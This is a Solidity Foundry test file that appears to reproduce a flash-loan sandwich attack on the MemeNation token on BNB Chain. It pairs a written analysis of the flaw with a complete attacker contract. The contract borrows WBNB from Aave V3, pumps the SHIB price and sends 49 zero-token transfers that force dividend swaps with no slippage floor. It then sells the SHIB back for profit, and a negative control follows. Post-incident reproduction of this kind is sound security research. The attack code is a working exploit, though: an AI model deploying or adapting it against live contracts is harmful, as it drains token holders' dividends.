// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import {Test} from "forge-std/Test.sol";

// MemeNation dividend-payout forced-swap drain PoC (BNB Chain, 2026-12-17). Offline suite.
//
// Reproduces the realized loss end to end on a localhost anvil fork warmed from the archive.
// Every protocol call is a typed call on the real verified BSC contracts in the snapshot: the
// Aave V3 flash loan, the PancakeSwap V2 router swaps, and the MemeNation (MEMEN) token with its
// dividend auto-payout. The only cheat is deal()/vm.label in the negative control; the exploit
// path uses no deal — its working capital is a real Aave V3 flash loan.
//
// @KeyInfo - Total Lost : 0.590718323011710338 BNB of MemeNation holders' dividends were spent on
//            SHIB at the attacker's inflated price in this tx; the attacker kept 0.345491803392314564
//            WBNB. The same attack ran in two more txs the same day (0.5907 + 1.6359 + 0.6925 BNB).
// Attacker : https://bscscan.com/address/0x6d122ea768ee5d036cb176fd47624baac218a5b7
// Attack Contract : https://bscscan.com/address/0x96cda8cd6f2955a9cf1a615b2dd2fc07c1160cc5
// Vulnerable Contract : https://bscscan.com/address/0xef9a61e7a7c4d2249c740c4c0458c992598c4714 (MemeNation, MEMEN)
// Attack Tx : https://bscscan.com/tx/0x79e16a5a2744258b0af95794297a5c27fc6cfe81665add58ba5e8fdeefd6b70b
//
// @Analysis
// Every MemeNation transfer that is not from or to an excluded address ends in _autoPayout(): it adds up
// the unpaid BNB dividends of the next AutoPayoutCount (5) holders in the payout list, swaps that BNB for
// the current reward token (SHIB) through PancakeSwap
// (swapExactETHForTokensSupportingFeeOnTransferTokens, amountOutMin 0) and sends the tokens to those
// holders. A transfer of 0 tokens is enough, so anyone can make the contract buy the reward token as many
// times as they like, at whatever price the pool has at that moment, with no slippage floor.
//
// The attacker flash-borrows 82.78 WBNB from Aave V3 (flashLoanSimple), buys SHIB with it to pump the
// SHIB/WBNB price, sends 0 MEMEN 49 times (each one makes MemeNation buy SHIB with up to five holders'
// dividends at the inflated price), sells the SHIB back into the pool those forced buys pushed up, and
// repays the loan plus premium. The forced buys are a classic sandwich: the attacker's own buy lifts the
// price, MemeNation's 0-slippage buys fill at the top, and the attacker's sell cashes out.
//
// Reconstruction forks one block before the attack tx and runs the same sequence from a fresh contract:
// MemeNation spends 0.590718323011710338 BNB and the profit is 0.345491803392314564 WBNB, both equal to
// the attack tx to the wei. The negative control runs the same WBNB->SHIB->WBNB round trip WITHOUT the 49
// forced payouts: with no sandwiched dividend buys to lift the price, the round trip only pays swap fees
// and loses money, isolating the forced payout as the sole source of the attacker's gain.
//
// Run offline: bash ../_shared/run-poc/run_poc.sh 2026-12-MemeNation_exp -vv  (foundry.toml pins cancun;
// the Aave V3 pool reverts under shanghai).

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}

interface IPancakeRouter {
    function swapExactTokensForTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external returns (uint256[] memory);
}

interface IAavePool {
    function flashLoanSimple(
        address receiver,
        address asset,
        uint256 amount,
        bytes calldata params,
        uint16 referralCode
    ) external;
}

contract MemeNation_exp is Test {
    IERC20 constant WBNB = IERC20(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
    address constant MEMEN = 0xeF9a61e7A7c4D2249c740c4c0458c992598c4714;

    MemeNationAttacker attackContract;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 139_936_775);
        attackContract = new MemeNationAttacker();
        vm.label(address(WBNB), "WBNB");
        vm.label(MEMEN, "MemeNation");
        vm.label(0x2859e4544C4bB03966803b044A93563Bd2D0DD4D, "SHIB");
        vm.label(0x10ED43C718714eb63d5aA57B78B54704E256024E, "PancakeSwap V2 Router");
        vm.label(0x6807dc923806fE8Fd134338EABCA509979a7e0cB, "Aave V3 Pool");
    }

    function testExploit() public {
        uint256 memenBnb = MEMEN.balance;

        attackContract.attack();

        uint256 spent = memenBnb - MEMEN.balance;
        uint256 profit = WBNB.balanceOf(address(attackContract));
        emit log_named_decimal_uint("MemeNation BNB spent on SHIB", spent, 18);
        emit log_named_decimal_uint("attacker WBNB profit", profit, 18);
        // Both from the attack tx: the BNB MemeNation sent to the router, and the WBNB the attack
        // contract kept after repaying the Aave flash loan and its premium.
        assertEq(spent, 590_718_323_011_710_338);
        assertEq(profit, 345_491_803_392_314_564);
    }

    // Negative control: the SAME WBNB->SHIB->WBNB round trip the exploit runs, but WITHOUT the 49
    // forced dividend payouts in between. With no sandwiched MemeNation buys to lift the SHIB price,
    // a plain buy-and-sell round trip only pays the router's swap fees, so it cannot profit and
    // MemeNation spends nothing. This isolates the forced auto-payout as the sole source of the gain.
    // Cheat-OK: the capital is dealt instead of flash-borrowed because the benign path has nothing
    // to repay a loan with.
    function testControlNoForcedPayout() public {
        uint256 seed = attackContract.LOAN();
        deal(address(WBNB), address(attackContract), seed);
        uint256 memenBnb = MEMEN.balance;
        uint256 startWbnb = WBNB.balanceOf(address(attackContract));

        attackContract.roundTripNoPayout();

        uint256 endWbnb = WBNB.balanceOf(address(attackContract));
        emit log_named_decimal_uint("control MemeNation BNB spent", memenBnb - MEMEN.balance, 18);
        emit log_named_decimal_uint("control attacker WBNB start", startWbnb, 18);
        emit log_named_decimal_uint("control attacker WBNB end", endWbnb, 18);
        // Without a MEMEN transfer there is no auto-payout, so MemeNation's dividends are never swapped.
        assertEq(MEMEN.balance, memenBnb, "control: MemeNation must spend nothing without the forced payout");
        // A plain round trip only loses to swap fees and price impact: no profit.
        assertLt(endWbnb, startWbnb, "control: round trip without the forced payout must not profit");
    }
}

contract MemeNationAttacker {
    IERC20 constant WBNB = IERC20(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
    IERC20 constant SHIB = IERC20(0x2859e4544C4bB03966803b044A93563Bd2D0DD4D);
    IERC20 constant MEMEN = IERC20(0xeF9a61e7A7c4D2249c740c4c0458c992598c4714);
    IPancakeRouter constant ROUTER = IPancakeRouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);
    IAavePool constant AAVE = IAavePool(0x6807dc923806fE8Fd134338EABCA509979a7e0cB);
    address constant RECIPIENT = 0xeDdCc31d69efaaeb1d0F7763019b1AAE38Eb441C; // the attack's 0-token transfer target

    uint256 public constant LOAN = 0x47cc85152d8692167; // 82.78 WBNB, the attack's loan
    uint256 constant PAYOUT_CALLS = 49; // as in the attack

    function attack() external {
        AAVE.flashLoanSimple(address(this), address(WBNB), LOAN, "", 0);
    }

    function executeOperation(
        address,
        uint256 amount,
        uint256 premium,
        address,
        bytes calldata
    ) external returns (bool) {
        require(msg.sender == address(AAVE), "not Aave");
        WBNB.approve(address(ROUTER), type(uint256).max);
        SHIB.approve(address(ROUTER), type(uint256).max);

        // 1. Buy SHIB with the whole loan: the SHIB/WBNB price goes up.
        swap(address(WBNB), address(SHIB), amount);

        // 2. Each 0-token transfer makes MemeNation buy SHIB with the next five holders' BNB dividends
        //    at the inflated price, with amountOutMin 0.
        for (uint256 i = 0; i < PAYOUT_CALLS; i++) {
            MEMEN.transfer(RECIPIENT, 0);
        }

        // 3. Sell the SHIB back into the pool the forced buys paid into; Aave pulls the loan and its
        //    premium back from the approval below.
        swap(address(SHIB), address(WBNB), SHIB.balanceOf(address(this)));
        WBNB.approve(address(AAVE), amount + premium);
        return true;
    }

    // Benign round trip for the negative control: buy SHIB with the whole balance and sell it back,
    // with NO MEMEN transfers, so no dividend auto-payout is forced.
    function roundTripNoPayout() external {
        WBNB.approve(address(ROUTER), type(uint256).max);
        SHIB.approve(address(ROUTER), type(uint256).max);
        swap(address(WBNB), address(SHIB), WBNB.balanceOf(address(this)));
        swap(address(SHIB), address(WBNB), SHIB.balanceOf(address(this)));
    }

    function swap(address from, address to, uint256 amount) internal {
        address[] memory path = new address[](2);
        (path[0], path[1]) = (from, to);
        ROUTER.swapExactTokensForTokens(amount, 0, path, address(this), block.timestamp);
    }
}
